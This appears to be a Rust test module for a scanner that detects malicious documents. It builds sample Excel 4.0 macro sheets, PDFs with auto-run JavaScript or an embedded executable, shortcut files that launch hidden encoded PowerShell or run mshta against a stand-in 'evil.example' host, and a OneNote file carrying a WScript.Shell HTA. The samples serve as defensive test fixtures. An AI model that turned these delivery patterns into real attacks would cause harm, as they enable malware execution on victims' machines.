    #[test]
    fn excel4_macro_sheets() {
        let rec = |t: u16, body: &[u8]| [&t.to_le_bytes()[..], &(body.len() as u16).to_le_bytes(), body].concat();
        // BOUNDSHEET: position, very hidden (2), macro sheet (1), name
        let sheet = |dt: u8| rec(0x85, &[0, 0, 0, 0, 2, dt, 2, 0, b'M', b'1']);
        let mut exec = vec![0u8; 22]; // FORMULA header, then rgce: ptgStr "calc", ptgFuncVar EXEC
        exec.extend([0x17, 4, 0, b'c', b'a', b'l', b'c', 0x42, 1, 110, 0]);
        let xls = |recs: Vec<Vec<u8>>| cfb(&[("Workbook", &recs.concat())]);
        assert_eq!(check(&xls(vec![sheet(1), rec(0x06, &exec)])), [XLM_EXEC]);
        assert_eq!(check(&xls(vec![sheet(1)])), ["Suspicious document: hidden or auto-run Excel 4.0 macro sheet"]);
        // a plain worksheet with the same formula bytes stays clean
        assert!(check(&xls(vec![sheet(0), rec(0x06, &exec)])).is_empty());
    }

    pub fn zlib(data: &[u8]) -> Vec<u8> {
        use std::io::Write;
        let mut e = flate2::write::ZlibEncoder::new(vec![], flate2::Compression::default());
        e.write_all(data).unwrap();
        e.finish().unwrap()
    }

    pub fn flate_obj(n: u32, dict: &str, body: &[u8]) -> Vec<u8> {
        let z = zlib(body);
        let mut v = format!("{n} 0 obj\n<</Filter/FlateDecode{dict}/Length {}>>stream\r\n", z.len()).into_bytes();
        v.extend(z);
        v.extend(b"\r\nendstream\nendobj\n");
        v
    }

    #[test]
    fn pdf_names_inside_object_streams() {
        let mut pdf = b"%PDF-1.7\n".to_vec();
        pdf.extend(flate_obj(4, "/Type/ObjStm/N 2/First 8", b"1 0 2 20 <</OpenAction 2 0 R>> <</S/JavaScript/JS(app.alert(1))>>"));
        assert_eq!(check(&pdf), ["Document: PDF runs JavaScript on open"]);
    }

    #[test]
    fn pdf_embedded_files_are_extracted() {
        let mut pdf = b"%PDF-1.7\n3 0 obj\n<</Type/Filespec/F(invoice.pdf.exe)/UF(invoice.pdf.exe)/EF<</F 5 0 R>>>>\nendobj\n".to_vec();
        pdf.extend(flate_obj(5, "/Type/EmbeddedFile", b"MZ\x90\0payload"));
        assert_eq!(embedded(&pdf), [("invoice.pdf.exe".to_string(), b"MZ\x90\0payload".to_vec())]);
        assert_eq!(check(&pdf), ["Suspicious document: PDF carries a program"]);
    }

    #[test]
    fn clean_pdf_stays_clean() {
        // the usual shape: OpenAction to fit the first page, compressed page content and fonts
        let mut pdf = b"%PDF-1.7\n1 0 obj\n<</Type/Catalog/Pages 2 0 R/OpenAction[3 0 R/Fit]>>\nendobj\n".to_vec();
        pdf.extend(flate_obj(4, "", b"BT /F1 12 Tf 72 712 Td (Hello, world) Tj ET"));
        pdf.extend(flate_obj(6, "/Type/ObjStm/N 1/First 4", b"7 0 <</Type/Font/Subtype/Type1/BaseFont/Helvetica>>"));
        assert!(check(&pdf).is_empty());
        assert!(embedded(&pdf).is_empty());
        assert!(pdf_parts(&pdf).inflated.windows(5).any(|w| w == b"Hello"));
    }

    /// A shortcut with a relative path and arguments (MS-SHLLINK, Unicode strings).
    pub fn lnk_file(target: &str, args: &str) -> Vec<u8> {
        let mut v = LNK.to_vec();
        v.extend(0x8u32.wrapping_add(0x20).wrapping_add(0x80).to_le_bytes()); // HasRelativePath | HasArguments | IsUnicode
        v.resize(0x4c, 0);
        for s in [target, args] {
            let w: Vec<u16> = s.encode_utf16().collect();
            v.extend((w.len() as u16).to_le_bytes());
            v.extend(w.iter().flat_map(|c| c.to_le_bytes()));
        }
        v
    }

    #[test]
    fn shortcut_running_encoded_powershell() {
        let ps = "..\\..\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe";
        let lnk = lnk_file(ps, "-w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA");
        assert_eq!(lnk_command(&lnk).unwrap().1, "-w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA");
        assert!(check(&lnk).contains(&"Shortcut: runs powershell with encoded arguments".to_string()));
        let dl = lnk_file("C:\\Windows\\System32\\mshta.exe", "https://evil.example/a.hta");
        assert!(check(&dl).contains(&"Shortcut: runs mshta with download arguments".to_string()));
    }

    #[test]
    fn clean_shortcut_stays_clean() {
        assert!(check(&lnk_file("..\\Program Files\\Mozilla Firefox\\firefox.exe", "-P default")).is_empty());
        // admin shortcuts run cmd and PowerShell with plain arguments all the time
        assert!(check(&lnk_file("C:\\Windows\\System32\\cmd.exe", "/k cd /d C:\\Tools")).is_empty());
    }

    #[test]
    fn onenote_files_are_extracted() {
        let mut one = ONENOTE.to_vec();
        one.extend(vec![0; 100]);
        let hta = b"<html><hta:application/><script>new ActiveXObject('WScript.Shell')</script>";
        one.extend(ONE_FILE);
        one.extend((hta.len() as u64).to_le_bytes());
        one.extend([0; 12]);
        one.extend(hta);
        one.extend(vec![0; 50]);
        assert_eq!(embedded(&one), [("embedded1.hta".to_string(), hta.to_vec())]);
    }
}
